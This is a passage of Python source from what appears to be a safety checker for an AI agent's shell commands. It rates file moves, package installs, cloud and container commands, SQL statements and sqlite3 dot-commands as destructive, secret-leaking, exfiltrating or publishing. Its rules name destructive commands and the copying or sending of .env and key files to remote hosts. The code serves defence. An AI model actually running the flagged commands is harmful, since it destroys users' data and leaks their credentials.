    # Moving a file git has no copy of out of the project, or to a name that looks like a log, cache or build output,
    # takes it to where deleting it next would pass as cleanup. The move itself is the moment to ask.
    if dest and base in _MOVES:
        for s, reason in _lost_files(src, policy, follow=False):
            final = (dest.rstrip("/\\") + "/" + os.path.basename(s.replace("\\", "/"))) if into_dir else dest
            outside = _outside_project(final, policy)
            if outside or _disposable(_project_rel(final, policy)):
                a.add("destructive", f"moves `{s}`, {_LOSS_WHY[reason]}, " + (f"out of the project to `{final}`" if outside else
                      f"to `{final}`, a name that looks like a log, cache or build output"),
                      f"Move it back: `mv {final} {s}` (before anything deletes it).")
                break
    # cp writes through a link at the destination; mv and ln put a new entry in place of the link itself
    replaced = _lost_files(finals, policy, follow=base not in _MOVES)
    if dest and any(s.lower() in ("/dev/null", "nul", "$null") for s in src):
        if replaced:
            a.add("destructive", f"empties `{replaced[0][0]}`, {_LOSS_WHY[replaced[0][1]]}", "None: the old contents are not saved anywhere.")
        else:
            a.add("change", f"empties `{dest}`", f"If it is in git: `git restore {dest}`.")
        return
    if replaced:
        a.add("destructive", f"replaces `{replaced[0][0]}`, {_LOSS_WHY[replaced[0][1]]}", "None: the old contents are not saved anywhere.")
    if base in _MOVES:
        a.add("change", f"moves or renames {_describe(src)} to `{dest}`", f"Move it back: `mv {dest} {' '.join(src[:1])}`" if dest else None)
    else:
        a.add("change", f"copies {_describe(src)} to `{dest}`" if dest else "copies files", f"Delete the copy at `{dest}` if it is new." if dest else None)
    for s in src:
        if is_secret_path(s, policy):
            a.add("secrets", f"copies `{s}`, which holds passwords or keys")
    # A folder copied whole takes its secret files along (`cp -r . /tmp/stage` copies .env), where a rename or the
    # next step can hide them from every check that goes by name
    whole = base == "ditto" or any(re.fullmatch(r"-[a-zA-Z]*[rRa][a-zA-Z]*", x) for x in flags) \
        or any(x in ("--recursive", "--archive", "/s", "/e", "/mir", "-recurse") for x in low)
    if whole and base not in _MOVES:
        for s in src[:5]:
            hit = _secret_inside(s, policy)
            if hit:
                a.add("secrets", f"copies `{s}` with `{hit}` inside, which holds passwords or keys",
                      f"Delete that copy of it at `{dest}`." if dest else "Delete the copy of it.")
                break


def _secret_inside(path: str, policy: dict, limit: int = 3000) -> str:
    """A secret file (.env, a key) inside this folder, as a path below it, or ''. Looks at a bounded number of files and
    skips .git and folders of build output and installed packages."""
    raw = path.strip().strip("\"'")
    if not raw or not policy.get("_cwd"):
        return ""
    top = Path(os.path.expanduser(raw))
    top = top if top.is_absolute() else _cwd(policy) / top
    try:
        if not top.is_dir():
            return ""
        seen = 0
        for folder, dirs, files in os.walk(top):
            dirs[:] = [d for d in dirs if d != ".git" and d.lower() not in _GENERATED and d.lower() not in _VENDOR_DIRS]
            for name in files:
                seen += 1
                if seen > limit:
                    return ""
                if _is_secret_name(name, policy):
                    return os.path.relpath(os.path.join(folder, name), top).replace("\\", "/")
    except OSError:
        return ""
    return ""


def _create(a, base, args, flags, text, policy):
    paths = [x for x in args if not x.startswith("-")]
    if base in ("mkdir", "md"):
        a.add("change", f"creates the folder {_describe(paths)}", f"Remove it while empty: `rmdir {' '.join(paths[:3])}`")
    elif base in ("new-item", "ni"):
        a.add("change", f"creates {_describe(paths)}", "Delete it if it is new.")
    elif base == "touch":
        a.add("change", f"creates {_describe(paths)} (or updates its date)", "Delete it if it is new.")
    elif base in ("set-content", "sc", "add-content", "ac", "out-file", "tee", "tee-object"):
        low = [x.lower() for x in args]
        appends = base in ("add-content", "ac") or any(x in ("-a", "--append", "-append") for x in low)
        targets = [p for p in paths if not re.fullmatch(r"(?i)-?(?:path|filepath|literalpath|value|encoding)", p)]
        replaced = [] if appends else _lost_files(targets, policy)
        if replaced:
            a.add("destructive", f"writes over `{replaced[0][0]}`, {_LOSS_WHY[replaced[0][1]]}", "None: the old contents are not saved anywhere.")
        else:
            a.add("change", f"writes to {_describe(paths)}", _git_restore_note(paths).replace("deleted files skip the Recycle Bin and Trash", "overwritten text is gone"))
    elif base in ("chmod", "chown", "chgrp", "icacls", "attrib", "takeown"):
        recursive = any(re.fullmatch(r"-[a-zA-Z]*R[a-zA-Z]*", x) or x.lower() in ("/t", "/s") for x in args)
        if recursive and ("777" in args or any(p in ("/", "~", ".") for p in paths)):
            a.add("destructive", "opens or changes permissions on many files at once", "Note the old permissions first (`ls -l`); otherwise hard to restore.")
        else:
            a.add("change", f"changes who may read, write or run {_describe(paths[1:] or paths)}", "Set the old permissions back (check them first with `ls -l`).")
    elif base in ("ln", "mklink"):
        force = any(x in ("--force", "--remove-destination") or re.fullmatch(r"-[a-zA-Z]*f[a-zA-Z]*", x) for x in flags)
        replaced = _lost_files(paths[-1:], policy, follow=False) if force and len(paths) >= 2 else []
        if replaced:
            a.add("destructive", f"puts a link in place of `{replaced[0][0]}`, {_LOSS_WHY[replaced[0][1]]}",
                  "None: the old contents are not saved anywhere.")
        else:
            a.add("change", "creates a link to a file or folder", "Delete the link.")
    elif base in ("tar", "unzip", "7z", "expand-archive", "gunzip", "zip", "compress-archive"):
        extract = base in ("unzip", "expand-archive", "gunzip") or (base in ("tar", "7z") and any("x" in f for f in flags + args[:1]))
        if "--remove-files" in args or (base == "zip" and any(re.fullmatch(r"-[a-zA-Z]*m[a-zA-Z]*", f) for f in flags)) \
                or (base == "7z" and "-sdel" in args):
            a.add("destructive", "packs files into an archive and deletes the originals",
                  "Unpack the archive again (if it was written completely).")
            return
        a.add("change", "unpacks an archive" if extract else "packs files into an archive", "Delete what it created.")
    elif base == "truncate":
        targets = [p for p in paths if not re.fullmatch(r"[\d.]+[KMGkmg]?", p)]
        if any(_unrecoverable(p, policy) for p in targets):
            a.add("destructive", f"cuts {_describe(targets)} down (data at the end is lost; it is in no commit)",
                  "None: the old contents are not saved anywhere.")
        else:
            a.add("change", f"cuts {_describe(targets)} down", _git_restore_note(targets))
    elif base in ("patch",):
        a.add("change", "applies a patch to files", "`patch -R` with the same patch, or `git restore`.")


def _packages(a, base, args, flags, text, policy):
    names = [x for x in args if not x.startswith("-")]
    sub = names[0].lower() if names else ""
    pkgs = names[1:]
    if base in ("npm", "pnpm", "yarn", "bun"):
        if sub:
            a.learn(f"{base} {sub}")
        # The script it runs, read from package.json (with its pre/post scripts)
        script = pkgs[0] if sub in ("run", "run-script", "rum", "urn") and pkgs else sub if sub in ("start", "test", "stop", "restart", "t") else None
        if script is None and base in ("yarn", "pnpm", "bun") and sub and sub not in (
                "install", "i", "add", "remove", "rm", "up", "upgrade", "update", "dlx", "create", "init", "why", "info", "list", "ls",
                "outdated", "audit", "publish", "link", "unlink", "cache", "config", "global", "exec", "x", "set", "version", "pack", "workspace", "workspaces", "dedupe", "import", "store", "patch", "login", "logout"):
            script = sub                                   # yarn build, pnpm lint: a package.json script
        if script:
            _package_script(a, base, "test" if script == "t" else script, policy, a.depth)
        if sub in ("install", "i", "add", "ci", "update", "up", "upgrade") or (base == "yarn" and not sub):
            a.add("network", f"downloads and installs packages{(' ' + _describe(pkgs)) if pkgs else ''}",
                  f"`{base} {'remove' if base != 'npm' else 'uninstall'} {' '.join(pkgs[:3])}`" if pkgs else "Restore package.json and the lock file from git.")
        elif sub in ("uninstall", "un", "remove", "rm", "r"):
            a.add("change", f"removes packages {_describe(pkgs)}", f"`{base} install {' '.join(pkgs[:3])}`")
        elif sub == "publish":
            a.add("publish", "publishes this package to the public registry", "`npm unpublish <pkg>@<version>` (within 72 hours only).")
        elif sub in ("unpublish", "deprecate"):
            a.add("destructive" if sub == "unpublish" else "publish", f"{sub}s a published package", None)
        elif sub == "test" or (sub == "run" and pkgs and re.search(r"test|spec|e2e", pkgs[0])):
            a.add("run", "runs the tests")
            a.proof("test")
        elif sub == "run" and pkgs and re.search(r"lint|check|type|build|ci|verify", pkgs[0]):
            a.add("run", f"runs the `{pkgs[0]}` script")
            a.proof("build" if "build" in pkgs[0] else "check")
        elif sub in ("run", "start", "exec", "dev"):
            a.add("run", f"runs the `{pkgs[0] if pkgs else sub}` script")
            a.proof("run")
        elif sub in ("ls", "list", "view", "info", "outdated", "audit", "why", "explain", "--version", "-v"):
            a.add("read", "reads package information")
        elif sub == "init":
            a.add("change", "creates a package.json", "Delete package.json.")
        else:
            a.add("run", f"runs `{base} {sub}`")
    elif base in ("npx", "pnpx", "bunx"):
        tool = names[0] if names else "a package"
        if re.search(r"playwright|cypress", tool):
            a.add("run", f"runs {tool}")
            a.proof("browser")
        elif re.search(r"jest|vitest|mocha|tsc|eslint|prettier|biome", tool):
            a.add("run", f"runs {tool}")
            a.proof("check")
        else:
            a.add("network", f"downloads (if needed) and runs `{tool}`")
    elif base in ("pip", "pip3", "uv", "poetry", "pipenv", "conda"):
        if sub in ("install", "add", "sync", "update", "upgrade"):
            a.add("network", f"downloads and installs Python packages{(' ' + _describe(pkgs)) if pkgs else ''}",
                  f"`{base} uninstall {' '.join(pkgs[:3])}`" if pkgs else None)
        elif sub in ("uninstall", "remove"):
            a.add("change", f"removes Python packages {_describe(pkgs)}", f"`{base} install {' '.join(pkgs[:3])}`")
        else:
            a.add("read", "reads package information")
    elif base == "composer":
        if sub in ("install", "update", "require", "upgrade"):
            a.add("network", "downloads and installs PHP packages", f"`composer remove {' '.join(pkgs[:3])}`" if sub == "require" and pkgs else None)
        elif sub == "remove":
            a.add("change", f"removes PHP packages {_describe(pkgs)}", f"`composer require {' '.join(pkgs[:3])}`")
        else:
            if sub in ("run-script", "run") and pkgs:
                _package_script(a, "composer", pkgs[0], policy, a.depth)
            a.add("run", f"runs `composer {sub}`")
    else:   # system package managers
        if sub in ("install", "add", "reinstall"):
            a.add("network", f"installs software on this computer: {_describe(pkgs)}", f"`{base} {'uninstall' if base in ('brew', 'choco', 'winget', 'scoop', 'gem', 'cargo') else 'remove'} {' '.join(pkgs[:3])}`")
        elif sub in ("remove", "uninstall", "purge", "erase", "autoremove"):
            a.add("change", f"uninstalls software: {_describe(pkgs)}", f"`{base} install {' '.join(pkgs[:3])}`")
        elif sub in ("update", "upgrade", "full-upgrade", "dist-upgrade"):
            a.add("network", "updates installed software")
        else:
            a.add("read", "reads package information")


def _build(a, base, args, flags, text, policy):
    names = [x for x in args if not x.startswith("-")]
    sub = names[0].lower() if names else ""
    if sub:
        a.learn(f"{base} {sub}")
    if base == "make":                                     # what the recipe runs counts, not just the word "make"
        _make_recipe(a, next((x for x in names if "=" not in x), None), policy, a.depth)
    if base in ("kill", "pkill", "killall", "taskkill", "stop-process", "spps"):
        low = [x.lower() for x in args]
        if base == "kill" and any(x in ("1", "-1") for x in names + [f for f in flags if f == "-1"]):
            a.add("destructive", "stops every process (or the system's first one), which can take the computer down", "Restart the computer.")
            return
        if base in ("pkill", "killall") or (base == "taskkill" and "/im" in low) or (base in ("stop-process", "spps") and "-name" in low):
            target = next((x for x in names if x.lower() not in ("/f", "/im", "/t")), "the programs")
            a.add("publish", f"stops every program named `{target}`, including ones this session didn't start (other people's, servers, this agent)",
                  "Start them again.")
            return
    if base == "go":
        if sub in ("test", "vet"):
            a.add("run", f"runs `go {sub}`")
            a.proof("test" if sub == "test" else "check")
        elif sub in ("build",):
            a.add("run", "builds the program")
            a.proof("build")
        elif sub in ("get", "install", "mod"):
            a.add("network", "downloads Go modules")
        else:
            a.add("run", f"runs `go {sub}`")
            a.proof("run")
    elif base == "cargo":
        if sub in ("test", "check", "clippy", "build"):
            a.add("run", f"runs `cargo {sub}`")
            a.proof("test" if sub == "test" else ("build" if sub == "build" else "check"))
        elif sub == "publish":
            a.add("publish", "publishes this crate to crates.io", "`cargo yank` (the version stays visible).")
        elif sub in ("install", "add"):
            a.add("network", "downloads Rust packages")
        else:
            a.add("run", f"runs `cargo {sub}`")
            a.proof("run")
    elif base in ("mvn", "gradle", "gradlew", "./gradlew", "ant", "sbt", "dotnet", "msbuild", "make", "cmake", "ninja", "bazel"):
        if re.search(r"\b(test|verify|check)\b", " ".join(names)):
            a.add("run", f"builds and runs the tests ({base})")
            a.proof("test")
        elif base == "dotnet" and sub in ("add", "restore"):
            a.add("network", "downloads .NET packages")
        elif base == "make" and re.search(r"\b(install|deploy|release|publish)\b", " ".join(names)):
            a.add("publish", f"runs `make {sub}`, which may install or deploy")
        else:
            a.add("run", f"builds the project ({base})")
            a.proof("build")
    elif base in ("terraform", "tofu", "pulumi"):
        if sub == "destroy":
            a.add("destructive", "deletes the real infrastructure this code describes", "Recreate with `apply`; any data in it is lost.")
        elif sub in ("apply", "up", "import", "taint", "state"):
            a.add("publish", "changes real cloud infrastructure", "Revert the code and apply again; review `plan` first.")
        elif sub in ("plan", "validate", "fmt", "show", "output", "preview"):
            a.add("read", f"checks infrastructure code (`{sub}`)")
            a.proof("check")
        else:
            a.add("network", f"runs `{base} {sub}`")
    elif base in ("kubectl", "helm", "oc"):
        if sub in ("delete", "uninstall", "drain") or (sub == "scale" and "--replicas=0" in args):
            a.add("destructive", "deletes or shuts down things in a live cluster", "Apply the old manifests again; deleted volumes may be lost.")
        elif sub in ("apply", "create", "replace", "patch", "scale", "set", "rollout", "install", "upgrade", "rollback", "edit", "label", "annotate", "cordon"):
            a.add("publish", "changes a live cluster", "`kubectl rollout undo deployment/<name>` or apply the previous manifests.")
        else:
            a.add("read", "reads cluster information")
    elif base == "docker" or base == "podman" or base == "docker-compose":
        words = " ".join(names)
        if re.search(r"\b(system|volume|image|container|network|builder) prune\b", words) or (sub in ("volume",) and "rm" in names) \
                or (sub in ("rm", "rmi") and "-f" in flags) or (re.search(r"\bdown\b", words) and ("-v" in flags or "--volumes" in flags)):
            a.add("destructive", "deletes containers, images or volumes (data in volumes is lost)", "Only from a backup.")
        elif sub == "push":
            a.add("publish", "uploads an image to a registry")
        elif sub in ("pull",):
            a.add("network", "downloads an image")
        elif sub in ("build",):
            a.add("run", "builds an image")
            a.proof("build")
        elif sub in ("run", "up", "start", "exec", "compose", "restart"):
            a.add("run", f"runs containers (`{base} {words[:40]}`)", "`docker stop <container>`, then `docker rm <container>`.")
        elif sub in ("stop", "kill", "rm", "rmi", "down"):
            a.add("change", f"stops or removes containers (`{base} {sub}`)", "Start them again.")
        else:
            a.add("read", "reads container information")
    elif base in ("gh", "glab") and names[:2] in (["pr", "merge"], ["mr", "merge"]):
        _merge_pr(a, base, names[2:3], policy)
    elif base == "gh":
        words = names[:2]
        if len(words) == 2 and words[1] in ("delete",):
            a.add("destructive", f"deletes a GitHub {words[0]}", None)
        elif len(words) == 2 and words[1] in ("create", "merge", "close", "comment", "review", "edit", "reopen", "upload", "ready", "fork"):
            a.add("publish", f"{words[1]}s a GitHub {words[0]} (others can see it)", "Close, edit or delete it on GitHub.")
        elif words and words[0] == "api" and re.search(r"(?i)-X\s*(POST|PUT|PATCH|DELETE)|--method\s+(POST|PUT|PATCH|DELETE)|-f\s|-F\s", text):
            a.add("destructive" if re.search(r"(?i)DELETE", text) else "publish", "changes things on GitHub through its API")
        else:
            a.add("read", "reads from GitHub")
    elif base in ("systemctl", "service", "restart-service", "stop-service", "start-service", "set-service", "launchctl", "sc"):
        if re.search(r"\b(stop|restart|reload|disable|mask|kill|start|enable)\b", " ".join(names).lower()) or base in ("restart-service", "stop-service", "start-service", "set-service"):
            a.add("publish", "starts, stops or restarts a running service (users of it may notice)", "Run the opposite command (start/stop).")
        else:
            a.add("read", "shows a service's status")
    elif base == "crontab":
        if "-r" in flags:
            a.add("destructive", "deletes all scheduled jobs (the whole crontab)", "Only from a backup (`crontab -l > backup.txt` first).")
        elif "-l" in flags:
            a.add("read", "lists scheduled jobs")
        else:
            a.add("change", "changes scheduled jobs", "Restore the previous list with `crontab <backup file>`.")
    elif base in ("shutdown", "reboot", "halt", "poweroff", "stop-computer", "restart-computer"):
        a.add("destructive", "shuts down or restarts the computer", "Start it again; unsaved work is lost.")
    elif base.startswith("mkfs") or base in ("fdisk", "parted", "diskpart", "wipefs", "format", "format-volume", "clear-disk", "remove-partition"):
        a.add("destructive", "erases or repartitions a disk", "Only from a backup.")
    elif base == "dd":
        if any(x.startswith("of=") for x in args):
            a.add("destructive", "writes raw data over a file or disk", "Only from a backup.")
        else:
            a.add("read", "copies raw data")
    elif base in ("kill", "pkill", "killall", "taskkill", "stop-process", "spps"):
        a.add("change", "stops running programs", "Start them again.")
    elif base in ("sendmail", "mail", "mutt", "msmtp", "send-mailmessage", "mailx"):
        a.add("publish", "sends an email", "Emails can't be unsent.")
    elif base in ("scp", "rsync", "sftp", "ftp", "pscp", "rclone"):
        _transfer(a, base, args, flags, text, policy)
    elif base in ("playwright", "playwright-cli", "cypress", "puppeteer"):
        a.add("run", f"drives a browser ({base})")
        a.proof("browser")


def _transfer(a, base, args, flags, text, policy):
    paths = [x for x in args if not x.startswith("-")]
    if base == "rclone":
        paths = paths[1:]
    remote = lambda p: bool(re.match(r"^([^/\\\s]+@)?[A-Za-z0-9.-]{2,}:", p)) and not re.match(r"^[A-Za-z]:[\\/]", p)
    if not paths:
        a.add("network", f"transfers files ({base})")
        return
    dest = paths[-1]
    sources = paths[:-1]
    if "--delete" in flags or any(f.startswith("--delete") for f in flags):
        a.add("destructive", "deletes files at the destination that aren't in the source", "Only from a backup of the destination.")
    if remote(dest):
        host = dest.split(":")[0].split("@")[-1]
        secret = [s for s in sources if is_secret_path(s, policy)]
        if secret:
            a.add("exfiltration", f"sends {_describe(secret)}, which hold passwords or keys, to {host}", "Change those passwords or keys.")
        a.add("publish", f"copies {_describe(sources)} to {host}", "Delete or overwrite the copies on the other computer.")
    else:
        a.add("network", f"downloads files to `{dest}`", f"Delete what it downloaded at `{dest}`.")


_SQL_READ = {"select", "show", "describe", "desc", "explain", "use", "set", "start", "begin", "commit", "rollback",
             "savepoint", "release", "help", "status", "checksum", "check", "analyze", "with", "values", "table", "pragma", "\\dt", "\\d"}
_BACKUP_UNDO = "Only from a database backup. Take one first (for MySQL: `mysqldump`; PostgreSQL: `pg_dump`)."
# A WHERE that names its rows exactly: each condition is a column equal to a value, or IN a list of values, joined by
# AND. Values are numbers, quoted strings ('…') and placeholders. A double-quoted "x" is not a value:
# SQLite reads it as a column when one has that name, so `WHERE id = "id"` would match every row.
_SQL_VALUE = r"(?:-?\d+(?:\.\d+)?|0x[0-9a-f]+|x?'(?:[^']|'')*'|\?\d*|[:@]\w+|\$\d+|%s|null)"
_SQL_COLUMN = r"(?:[a-z_][\w$]*|`[^`]+`|\[[^\]]+\]|\"[^\"]+\")"
_SQL_EXACT = re.compile(rf"(?:{_SQL_COLUMN}\.)*{_SQL_COLUMN}\s*(?:==?\s*{_SQL_VALUE}|\s+in\s*\(\s*{_SQL_VALUE}(?:\s*,\s*{_SQL_VALUE})*\s*\))")


def _sql_rows_named(where: str) -> bool:
    """True when the WHERE picks its rows exactly. Anything else (a range, a pattern, a function, OR, a column
    compared with a column or with itself, a bare `1`) can match every row, so it is weighed like no WHERE at all."""
    w = re.sub(r"'(?:[^']|'')*'", "''", where.strip())          # an `and` or `)` inside a value splits nothing
    w = re.sub(r"\s+(?:returning|limit|order\s+by)\b.*$", "", w)
    parts = re.split(r"\s+and\s+", w) if w else []
    for p in parts:
        p = p.strip()
        while p.startswith("(") and p.count("(") > p.count(")"):
            p = p[1:].strip()
        while p.endswith(")") and p.count(")") > p.count("("):
            p = p[:-1].strip()
        while p.startswith("(") and p.endswith(")") and p.count("(") == 1:
            p = p[1:-1].strip()
        if not _SQL_EXACT.fullmatch(p) or re.match(r"(?:true|false|null|not)\b", p):
            return False
        if p.count(",") >= 20:      # IN (1, 2, … 200): a long list of rows is a bulk change, not a few named ones
            return False
    return bool(parts)


# One SQL token: a quoted string, a comment, a statement end, or plain text. Single-quoted strings are emptied
# and comments dropped, so a `;` or `<` inside a value (`WHERE note = 'a; b < c'`) can't split or flag anything.
_SQL_TOKEN = re.compile(r"'(?:\\.|''|[^'\\])*'?|\"(?:\\.|\"\"|[^\"\\])*\"?|`[^`]*`?|--(?=\s|$)[^\n]*|#[^\n]*|/\*.*?(?:\*/|$)"
                        r"|;|\\[Gg]|[^'\"`;#/\\-]+|.", re.S)


def _split_sql(sql: str) -> list:
    out, current = [], []
    for m in _SQL_TOKEN.finditer(sql):
        tok = m.group(0)
        if tok == ";" or tok in ("\\G", "\\g"):
            out.append("".join(current))
            current = []
        elif tok.startswith(("--", "#", "/*")):
            current.append(" ")
        elif tok.startswith("'"):
            current.append("''")
        else:
            current.append(tok)
    out.append("".join(current))
    return [s.strip() for s in out if s.strip()]


def _sql_statements(text: str) -> list:
    """The SQL in a database command: what follows -e / --execute / -c / --command, split into statements."""
    m = re.search(r"(?:^|\s)(?:-e|--execute|-c|--command|-Query)(?:=|\s+)(\"(?:\\.|[^\"\\])*\"|'[^']*'|\S+)", text)
    if not m:
        return []
    sql = m.group(1)
    if sql[:1] in "\"'" and sql[-1:] == sql[:1]:
        sql = sql[1:-1]
    return _split_sql(sql)


_SQL_SOURCE = re.compile(r"(?is)^(?:source|\\\.|\.read)\s+(.+?)\s*$")
_SQL_FILE_LIMIT = 5_000_000
_SQL_BASE = [Path(".")]          # the folder the command runs in (set for each command read)


def _read_sql_file(path: str):
    """The text of a SQL file a command is about to run, or None if it can't be read."""
    path = path.strip().strip("\"'")
    if os.name == "nt":
        m = re.match(r"^/([a-zA-Z])/(.*)$", path)                  # Git Bash's /c/Users/… is C:/Users/…
        if m:
            path = f"{m.group(1)}:/{m.group(2)}"
    p = Path(os.path.expanduser(path))
    for candidate in ([p] if p.is_absolute() else [_SQL_BASE[0] / p, project_dir() / p, Path.cwd() / p]):
        try:
            if candidate.is_file():
                with open(candidate, "r", encoding="utf-8", errors="replace") as f:
                    return f.read(_SQL_FILE_LIMIT)
        except OSError:
            pass
    return None


def _sql_files(args: list, statements: list, op: str, prev_segment: str) -> list:
    """SQL files the command runs: `-e "source f.sql"`, `mysql < f.sql`, `cat f.sql | mysql`."""
    files = [m.group(1) for s in statements for m in [_SQL_SOURCE.match(s)] if m]
    for i, x in enumerate(args):
        if x == "<" and i + 1 < len(args):
            files.append(args[i + 1])
        elif x.startswith("<") and len(x) > 1 and not x.startswith("<<"):
            files.append(x[1:])
    if op == "|" and prev_segment:
        toks = _tokens(prev_segment)
        if toks and _base(toks[0]) in ("cat", "type", "gc", "get-content"):
            files += [t for t in toks[1:] if not t.startswith("-")][:1]
    return files


# Tables that hold the copy you would restore from: customers_backup_2023, orders_old, audit_log, users_bak…
_BACKUP_TABLE = re.compile(r"(?i)(?:^|[_.$-])(backups?|bak|bkp|archived?|archives|old|history|hist|audit|snapshots?|copy|restore|deleted)(?:$|[_.$-]|\d)")
_SQL_NAME = r"[`\"\[]?([\w$.]+)[`\"\]]?"
_SQL_ALIAS = re.compile(r"\b(?:from|join|update|using)\s+" + _SQL_NAME +
                        r"(?:\s+(?:as\s+)?(?!(?:join|inner|left|right|outer|cross|natural|straight_join|on|set|where|using|group|order|limit)\b)(\w+))?")


def _sql_tables(s: str) -> list:
    """The tables a write statement actually writes to (lower-case statement in), with aliases resolved:
    in `DELETE b FROM customers_backup_2023 b JOIN …` that is customers_backup_2023."""
    head = s.split(" where ", 1)[0]
    aliases = {}
    for table, alias in _SQL_ALIAS.findall(head):
        aliases.setdefault(table.split(".")[-1], table)
        if alias:
            aliases[alias] = table
    found = []
    if head.startswith("delete"):
        m = re.match(r"delete\s+(?:(?:low_priority|quick|ignore)\s+)*(?!from\b)(.+?)\s+from\b", head)
        if m:                                                      # DELETE t1, t2 FROM … (MySQL multi-table)
            found += [aliases.get(x.strip("`\"[] ").split(".")[-1], x.strip("`\"[] ")) for x in m.group(1).split(",")]
        else:                                                      # DELETE FROM t …
            found += re.findall(r"\bfrom\s+(?:only\s+)?" + _SQL_NAME, head)[:1]
    elif head.startswith("update"):
        m = re.match(r"update\s+(?:(?:low_priority|ignore|only)\s+)*" + _SQL_NAME, head)
        if m:
            found.append(m.group(1))
        set_part = s.split(" set ", 1)[1].split(" where ", 1)[0] if " set " in s else ""
        found += [aliases.get(al, al) for al in re.findall(r"(?:^|,)\s*`?(\w+)`?\.`?\w+`?\s*=", set_part)]
    m = re.match(r"(?:drop|truncate)\s+(?:temporary\s+)?(?:table\s+)?(?:if\s+exists\s+)?(.+)", s)
    if m:
        found += [x.strip("`\"[] ") for x in m.group(1).split(",")]
    return [t.split(".")[-1] for t in found if t]


# The database's own catalogue: one row there is a whole table (SQLite's sqlite_master, PostgreSQL's pg_catalog,
# MySQL's mysql schema, information_schema)
_SQL_CATALOGUE = re.compile(r"\b(?:sqlite_(?:master|schema|temp_master|temp_schema)|pg_catalog\.\w+|pg_(?:class|attribute|namespace|"
                            r"database|proc|trigger|index)|information_schema\.\w+|mysql\.\w+|sys\.\w+)\b")


def _sql_kind(statement: str):
    s = re.sub(r"\s+", " ", statement).strip().lower()
    first = s.split(" ", 1)[0]
    if first in ("delete", "update", "insert", "replace", "drop", "alter", "truncate") and \
            any(_SQL_CATALOGUE.search(t) for t in _sql_tables(s)):
        return "destructive", "writes the database's own list of tables, where removing one row removes a whole table"
    if first == "pragma" and re.match(r"pragma (?:\w+\.)?(?:writable_schema|trusted_schema)\s*(?:=|\()\s*['\"]?(?:on|1|true|yes)", s):
        return "destructive", "lets SQL write the database's own list of tables (`writable_schema`), which can remove whole tables or corrupt the file"
    if first == "with":
        # The statement after the WITH list is what runs (and in PostgreSQL a DELETE or UPDATE can sit inside it)
        m = re.search(r"\b(?:delete|(?<!for )update|truncate|drop|insert|replace\s+into)\s", s)
        if m:
            return _sql_kind(s[m.start():])
    if first == "create" and re.match(r"create (?:or replace )?(?:temp |temporary )?(?:definer ?= ?\S+ )?(?:constraint )?"
                                      r"(?:trigger|function|procedure|rule|event)\b", s):
        # A trigger, rule, function or scheduled event: weigh the statements in its body, which run later
        for m in re.finditer(r"\b(?:begin|for each row|do(?: also| instead)?|as \$\w*\$)\s+", s):
            kind, why = _sql_kind(s[m.end():])
            if kind == "destructive":
                return "destructive", f"sets up code in the database that {why}, each time it runs"
        return "change", "changes the database"
    if first in ("delete", "update", "drop", "truncate"):
        backups = [t for t in _sql_tables(s) if _BACKUP_TABLE.search(t)]
        if backups:
            verb = "changes rows in" if first == "update" else "deletes data from"
            return "destructive", (f"{verb} `{backups[0]}`, which looks like a backup, archive or audit copy: "
                                   "the place data is restored from, so this can remove the way back")
    if first in ("drop", "truncate") or re.match(r"(flushall|flushdb)\b", s) or re.search(r"\.drop(database)?\s*\(", s):
        return "destructive", "drops or empties a table or database (its data is gone)"
    joined = re.search(r"\b(join|using)\b", s.split(" where ", 1)[0])
    if first == "delete":
        where = re.search(r"\bwhere\b(.*)$", s)
        if joined:
            return "destructive", "deletes every row that matches another table (a join), which can be many rows"
        if not where:
            return "destructive", "deletes every row in a table"
        if not _sql_rows_named(where.group(1)):
            return "destructive", "deletes every row matching a condition, which can be many rows"
        return "change", "deletes specific rows"
    if first == "update":
        where = re.search(r"\bwhere\b(.*)$", s)
        if joined and not where:
            return "destructive", "changes every row that matches another table (a join), which can be many rows"
        if not where:
            return "destructive", "changes every row in a table"
        if not _sql_rows_named(where.group(1)):
            return "destructive", "changes every row matching a condition, which can be many rows"
        return "change", "changes specific rows"
    if first == "alter" and re.search(r"\bdrop\b", s):
        return "destructive", "removes a column or index from a table (its data is gone)"
    if first in ("insert", "replace", "alter", "create", "rename", "grant", "revoke", "load", "call", "merge", "upsert", "optimize", "repair"):
        return "change", "changes the database"
    if first in _SQL_READ or first.startswith("\\"):
        return "read", "reads from the database"
    return "change", "runs a database command"


def _sqlite_split(sql: str) -> list:
    """sqlite3 input split into statements: a line starting with `.` is a dot-command of its own (.shell, .read…);
    everything else is SQL, split at each `;`."""
    out, pending = [], []
    for line in (sql or "").split("\n"):
        if line.strip().startswith("."):
            if pending:
                out += _split_sql("\n".join(pending))
                pending = []
            out.append(line.strip())
        else:
            pending.append(line)
    if pending:
        out += _split_sql("\n".join(pending))
    return out


# sqlite3 takes a dot-command by the start of its name (.she for .shell, .res for .restore). The fewest letters each
# is matched by here; for a few that is fewer than sqlite3 itself needs, so a doubtful start is read as the riskier
# command. Order matters: the first name that fits wins.
_SQLITE_DOT_NAMES = ((".shell", 2), (".system", 2), (".restore", 3), (".read", 2), (".load", 2), (".log", 3), (".output", 1),
                     (".once", 2), (".open", 2), (".save", 2), (".backup", 2), (".clone", 2), (".import", 2), (".trace", 2),
                     (".archive", 2), (".session", 3), (".selftest", 3), (".excel", 3))
_SQLITE_WRITERS = (".output", ".once", ".save", ".backup", ".clone", ".log", ".trace", ".excel")
_SQLITE_PIPES = (".output", ".once", ".import", ".read", ".log", ".trace")       # `|command` in place of a file name


def _sqlite_dot_name(word: str) -> str:
    w = word.lower()
    for name, least in _SQLITE_DOT_NAMES:
        if len(w) > least and name.startswith(w):
            return name
    return w


def _sqlite_pipe(arg: str):
    """The command in `.output |command` (and .once, .import, .read…): sqlite3 runs it in place of opening a file.
    None when the argument names a file."""
    m = re.search(r"""(?:^|\s)(['"]?)\|(.*)""", arg, re.S)
    if not m:
        return None
    cmd, quote = m.group(2), m.group(1)
    if quote and quote in cmd:
        cmd = cmd[:cmd.rindex(quote)]
    return cmd.strip()


def _sqlite_runs(a, cmd: str, policy: dict, feeds: bool = False) -> None:
    """A command sqlite3 runs for a dot-command. With `feeds`, sqlite3 writes its query results into the command, so
    it is read as `sqlite3 | command`: a shell or xargs on the receiving end is judged as it is anywhere else."""
    if not cmd:
        return
    if a.depth >= 3:
        _unreadable(a, "has sqlite3 run a command nested too deep to read")
        return
    inner = analyse_command(("sqlite3 | " if feeds else "") + cmd, policy, a.depth + 1)
    for f in inner.findings:
        if f["cat"] not in ("read", "run"):
            a.add(f["cat"], f"has sqlite3 run `{cmd[:60]}`: {f['why']}", f.get("undo"),
                  **{k: v for k, v in f.items() if k not in ("cat", "why", "undo")})


